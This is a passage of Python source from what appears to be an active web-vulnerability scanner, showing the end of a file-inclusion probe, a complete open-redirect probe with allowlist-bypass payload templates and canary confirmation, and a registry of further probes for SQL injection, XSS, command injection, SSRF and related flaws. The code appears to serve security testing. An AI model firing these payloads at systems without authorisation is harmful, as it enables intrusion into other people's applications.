                            confirmation="control request for a non-existent file did not return the signature",
                            extra={"payload": payload, "proof": probe.proof(
                                [("payload", payload, "file read", None),
                                 ("control", bogus, "non-existent file control", None)],
                                [{"type": "regex", "req": "payload", "pattern": "FILE_SIGNATURE", "expect": True},
                                 {"type": "regex", "req": "control", "pattern": "FILE_SIGNATURE", "expect": False}])})
    return probe.result("not_vulnerable", "no traversal/inclusion payload returned local file contents")


# ---------------------------------------------------------------------------
# Open redirect
# ---------------------------------------------------------------------------
def open_redirect_probe(probe: Probe):
    if probe.technique != "external_location":
        raise BlockedRequest("technique must be external_location")
    v = probe.default_value("/")
    base, _, _ = probe.send(v, "baseline")
    if _logged_out(probe, base):
        return probe.result("inconclusive", "baseline redirected to login; session not authenticated")

    def check(payload, canary, label):
        r, body, _ = probe.send(payload, label)
        loc = r.headers.get("location", "")
        target = urljoin(probe.sess.public_base + probe.path, loc) if loc else ""
        host = (urlparse(target).hostname or "").lower()
        return r, loc, host == canary

    templates = ["https://{c}/", "//{c}/", "https:{c}"]
    # allowlists implemented as substring checks: keep an allowed URL (the supplied value or
    # one observed in the application's own links) inside the attacker URL
    for allowed in dict.fromkeys([v, *probe.observed]):
        if re.match(r"https?://", allowed):
            templates.append("https://{c}/?u=" + allowed.replace("{", "").replace("}", ""))
    for template in templates:
        canary = f"vx{secrets.token_hex(4)}.invalid"
        r, loc, hit = check(template.format(c=canary), canary, f"external {template}")
        if not hit:
            continue
        canary2 = f"vx{secrets.token_hex(4)}.invalid"
        _, loc2, hit2 = check(template.format(c=canary2), canary2, f"confirm {template}")
        if hit2:
            return probe.result("verified",
                                f"HTTP {r.status_code} Location header points to attacker-chosen external host",
                                f"Location: {loc}", confirmation=f"fresh canary also reflected: Location: {loc2}",
                                extra={"location": loc, "proof": probe.proof(
                                    [("payload", template.format(c=canary), "external canary", None)],
                                    [{"type": "location_host", "req": "payload", "host": canary}])})
        return probe.result("detected_unverified", "external Location seen once but not reproduced", f"Location: {loc}")
    return probe.result("not_vulnerable", "no external host was accepted into the Location header")


def _multi_session_only(probe):
    raise BlockedRequest("this technique runs through its own multi-account tool")


PROBES = {
    "idor_active_probe": (_multi_session_only, ("cross_account",)),
    "sqli_active_probe": (sqli_probe, ("error_based", "boolean_based", "time_based", "auth_bypass")),
    "xss_active_inject": (xss_probe, ("reflected", "dom")),
    "cmdi_active_probe": (cmdi_probe, ("output_based", "time_based")),
    "lfi_active_probe": (lfi_probe, ("path_traversal",)),
    "open_redirect_probe": (open_redirect_probe, ("external_location",)),
}


def _register_extra():
    from extra_checks import cors_probe, ssrf_probe, graphql_probe, data_exposure_probe
    PROBES.update({
        "data_exposure_probe": (data_exposure_probe, ("sensitive_fields",)),
        "cors_misconfig_probe": (cors_probe, ("origin_reflection",)),
        "ssrf_active_probe": (ssrf_probe, ("canary_callback",)),
        "graphql_probe": (graphql_probe, ("introspection",)),
    })


_register_extra()


def run_probe(tool, technique, sess, path, method, parameter, params, body_format="form",
              observed=None):
    """observed: example values of this parameter seen in real traffic (attack-surface
    ledger); probes may use them in addition to the model-supplied value."""
    fn, techniques = PROBES[tool]
    if technique not in techniques:
        raise BlockedRequest(f"technique must be one of {list(techniques)}")
    probe = Probe(tool, technique, sess, path, method.upper(), parameter, params, body_format)
    probe.observed = [str(v) for v in (observed or []) if v not in (None, "")][:3]
    try:
        return fn(probe)
    except BlockedRequest:
        raise
    except httpx.HTTPError as exc:
        return probe.result("inconclusive", f"HTTP error during probe: {type(exc).__name__} "
                            f"connecting to {probe.sess.public_base} (check protocol/port)")
